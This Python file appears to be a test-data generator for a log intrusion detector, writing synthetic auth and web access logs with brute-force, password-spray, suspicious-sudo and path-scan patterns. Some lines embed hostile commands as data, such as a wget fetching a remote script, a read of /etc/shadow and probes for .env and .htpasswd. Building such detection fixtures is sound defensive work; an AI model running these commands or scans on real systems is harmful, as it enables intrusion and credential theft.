"""Attack simulator (DFD process 6.0): writes realistic auth.log and access.log text
containing normal activity plus each attack the five rules should catch.
Addresses use the documentation ranges (RFC 5737), so they never point at real hosts.
"""
import random
from datetime import datetime, timedelta, timezone

NORMAL_USERS = ["alice", "bob", "carol", "deploy"]
OFFICE_IPS = ["192.0.2.10", "192.0.2.11", "192.0.2.12"]
BRUTE_IP = "203.0.113.45"
SPRAY_IP = "198.51.100.23"
SCAN_IP = "203.0.113.77"
SPRAY_USERS = ["admin", "oracle", "test", "postgres", "ubuntu", "guest", "support", "ftpuser"]
PAGES = ["/", "/index.html", "/about.html", "/products.php?id=3", "/contact", "/static/site.css", "/static/app.js"]
SCAN_PATHS = ["/admin", "/backup.zip", "/.git/config", "/wp-login.php", "/phpmyadmin", "/.env", "/config.php.bak",
              "/server-status", "/admin/login", "/db.sql", "/old", "/test.php", "/.htpasswd", "/api/v1/users"]


def _syslog(ts: datetime, host: str, proc: str, pid: int | None, msg: str) -> str:
    stamp = ts.strftime("%b %d %H:%M:%S").replace(" 0", "  ", 1) if ts.day < 10 else ts.strftime("%b %d %H:%M:%S")
    tag = f"{proc}[{pid}]" if pid else proc
    return f"{stamp} {host} {tag}: {msg}"


def auth_log(start: datetime | None = None, seed: int = 7) -> str:
    rng = random.Random(seed)
    t = (start or datetime.now(timezone.utc) - timedelta(hours=2)).replace(microsecond=0)
    host = "web01"
    lines: list[tuple[datetime, str]] = []

    def add(ts, proc, msg, pid=None):
        lines.append((ts, _syslog(ts, host, proc, pid or rng.randint(1000, 9999), msg)))

    # Normal day: key logins, sessions, routine sudo
    for i in range(30):
        ts = t + timedelta(minutes=3 * i, seconds=rng.randint(0, 50))
        user, ip = rng.choice(NORMAL_USERS), rng.choice(OFFICE_IPS)
        add(ts, "sshd", f"Accepted publickey for {user} from {ip} port {rng.randint(40000, 60000)} ssh2: ED25519 SHA256:k3y{i}")
        add(ts + timedelta(seconds=1), "sshd", f"pam_unix(sshd:session): session opened for user {user}(uid=1001) by (uid=0)")
        if i % 7 == 0:
            add(ts + timedelta(seconds=40), "sudo", f"   {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx", pid=None)
        add(ts + timedelta(minutes=2), "sshd", f"pam_unix(sshd:session): session closed for user {user}")
    # One honest typo: a single failure followed by success (must NOT alert)
    add(t + timedelta(minutes=20), "sshd", f"Failed password for bob from {OFFICE_IPS[1]} port 50112 ssh2")
    add(t + timedelta(minutes=20, seconds=9), "sshd", f"Accepted password for bob from {OFFICE_IPS[1]} port 50113 ssh2")

    # 1. Brute force on root, then 2. success after failures on 'deploy'
    b = t + timedelta(minutes=35)
    for i in range(24):
        add(b + timedelta(seconds=6 * i), "sshd", f"Failed password for root from {BRUTE_IP} port {50000 + i} ssh2")
    s = t + timedelta(minutes=50)
    for i in range(6):
        add(s + timedelta(seconds=8 * i), "sshd", f"Failed password for deploy from {BRUTE_IP} port {51000 + i} ssh2")
    add(s + timedelta(seconds=55), "sshd", f"Accepted password for deploy from {BRUTE_IP} port 51010 ssh2")

    # 3. Password spray: one IP, many usernames, one or two tries each
    p = t + timedelta(minutes=65)
    for i, user in enumerate(SPRAY_USERS):
        add(p + timedelta(seconds=20 * i), "sshd", f"Invalid user {user} from {SPRAY_IP} port {52000 + i}")
        add(p + timedelta(seconds=20 * i + 1), "sshd", f"Failed password for invalid user {user} from {SPRAY_IP} port {52000 + i} ssh2")

    # 4. Suspicious sudo by the compromised account
    q = s + timedelta(minutes=3)
    add(q, "sudo", "   deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.9/x.sh -O /tmp/x.sh")
    add(q + timedelta(seconds=30), "sudo", "   deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow")
    add(q + timedelta(seconds=50), "sudo", "   deploy : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/sbin/visudo")

    # A malformed line, to show the parser rejects it without stopping
    lines.append((t + timedelta(minutes=90), "this line is not a valid syslog record"))
    lines.sort(key=lambda pair: pair[0])
    return "\n".join(line for _, line in lines) + "\n"


def access_log(start: datetime | None = None, seed: int = 11) -> str:
    rng = random.Random(seed)
    t = (start or datetime.now(timezone.utc) - timedelta(hours=2)).replace(microsecond=0)
    lines: list[tuple[datetime, str]] = []

    def add(ts, ip, method, path, status, size):
        stamp = ts.strftime("%d/%b/%Y:%H:%M:%S +0000")
        ua = "Mozilla/5.0 (X11; Linux x86_64)" if ip != SCAN_IP else "gobuster/3.6"
        lines.append((ts, f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"'))

    for i in range(120):
        ts = t + timedelta(seconds=45 * i + rng.randint(0, 30))
        ip = rng.choice(OFFICE_IPS + ["192.0.2.50", "192.0.2.51"])
        add(ts, ip, "GET", rng.choice(PAGES), 200, rng.randint(400, 9000))
        if i % 25 == 0:
            add(ts + timedelta(seconds=2), ip, "GET", "/favicon.ico", 404, 196)  # normal 404s must not alert
    # 5. Wordlist scan: many 404/403/401 responses from one IP within a minute
    w = t + timedelta(minutes=40)
    for i, path in enumerate(SCAN_PATHS * 2):
        status = 401 if "login" in path else 403 if path.startswith("/.ht") or path == "/server-status" else 404
        add(w + timedelta(seconds=2 * i), SCAN_IP, "GET", path, status, 196)
    lines.sort(key=lambda pair: pair[0])
    return "\n".join(line for _, line in lines) + "\n"


SAMPLES = {
    "auth": ("simulated_auth.log", auth_log),
    "web": ("simulated_access.log", access_log),
}
